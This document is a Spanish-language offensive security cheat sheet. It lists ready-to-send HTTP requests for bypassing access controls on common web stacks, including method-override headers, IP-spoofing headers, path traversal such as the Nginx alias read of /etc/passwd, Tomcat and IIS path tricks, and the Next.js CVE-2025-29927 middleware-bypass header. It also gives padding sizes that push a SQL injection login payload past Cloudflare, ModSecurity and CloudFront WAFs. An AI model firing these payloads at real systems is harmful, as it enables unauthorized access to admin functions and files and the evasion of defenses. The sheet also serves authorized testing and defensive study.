# 🦕 Access Control Bypass.

**`⃤⃞⃟⃤`** Stack Generico.
```bash
# Usualmente van por POST y el DELETE se puede cambiar por otros metodos.
POST /recurso HTTP/1.1
X-HTTP-Method-Override: DELETE
-----------------------------------
POST /recurso HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=DELETE
-----------------------------------
POST /recurso?_method=DELETE HTTP/1.1
------------------------------------
# Headers.
GET /admin HTTP/1.1
X-Forwarded-For: 127.0.0.1
------------------------------------
GET / HTTP/1.1
X-Original-URL: /admin
------------------------------------
# Confusion.
GET /admin%23/../public HTTP/1.1
GET /admin%3f.json HTTP/1.1
GET /login/../dashboard
GET /api/admin/users/ HTTP/1.1 
GET /api/public/../admin/users HTTP/1.1
```
**`⃤⃞⃟⃤`** Nginx + Node/Express.
```bash
GET /admin/ HTTP/1.1
GET /admin%2f HTTP/1.1
GET /public/%2e%2e/admin HTTP/1.1
------------------------------------
# Nginx alias traversal.
GET /static../ HTTP/1.1
GET /static../etc/passwd HTTP/1.1
```
**`⃤⃞⃟⃤`** Apache + PHP.
```bash
# Windows
GET /ADMIN HTTP/1.1
-----------------------------------
# Laravel/Symfony con override.
POST /recurso HTTP/1.1

_method=DELETE
```
**`⃤⃞⃟⃤`** Tomcat / Spring Boot.
```bash
GET /..;/admin HTTP/1.1
GET /admin;jsessionid=abc123 HTTP/1.1
GET /admin/..;/admin HTTP/1.1
GET /public/..;/admin HTTP/1.1
GET /admin/ HTTP/1.1
```
**`⃤⃞⃟⃤`** Django / Flask.
```bash
GET /admin/ HTTP/1.1
```
**`⃤⃞⃟⃤`** Next.js middleware bypass (CVE-2025-29927).
```bash
# Versiones (11.1.4–13.5.6, 14.0–14.2.24, 15.0–15.2.2).
GET /admin HTTP/1.1
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```
**`⃤⃞⃟⃤`** IIS / ASP.NET.
```bash
GET /ADMIN HTTP/1.1
GET /admin/ HTTP/1.1
GET /admin\..\secret HTTP/1.1
GET /admin%5c..%5csecret HTTP/1.1
GET /admin. HTTP/1.1
```
## Link Util.
https://github.com/grrrdog/weird_proxies

# 🦕 Waf Bypass Oversized Requests.
> Agregar miles de caracteres antes del payload.

**`⃤⃞⃟⃤`** Cloudflare.
```bash
POST / HTTP/1.1
Host: example.com
Content-Length: 8249

foo=8172_Caracteres&username=admin'+OR+1=1--+-&password=admin
```
```bash
python3 -c 'print("A" * 8172)' | wl-copy
```
**`⃤⃞⃟⃤`** ModSecurity.
```bash
POST / HTTP/1.1
Host: example.com
Content-Length: 8249

foo=131072_Caracteres&username=admin'+OR+1=1--+-&password=admin
```
```bash
1. python3 -c 'print("A" * 131072)' | wl-copy
2. python3 -c 'print("A" * 1048576)' | wl-copy
```
**`⃤⃞⃟⃤`** Aws / Cloudfront.
```bash
POST / HTTP/1.1
Host: example.com
Content-Length: 8249

foo=8192_Caracteres&username=admin'+OR+1=1--+-&password=admin
```
```bash
1. python3 -c 'print("A" * 8192)' | wl-copy
2. python3 -c 'print("A" * 16384)' | wl-copy
```
https://www.blackhillsinfosec.com/bypassing-wafs-using-oversized-requests/




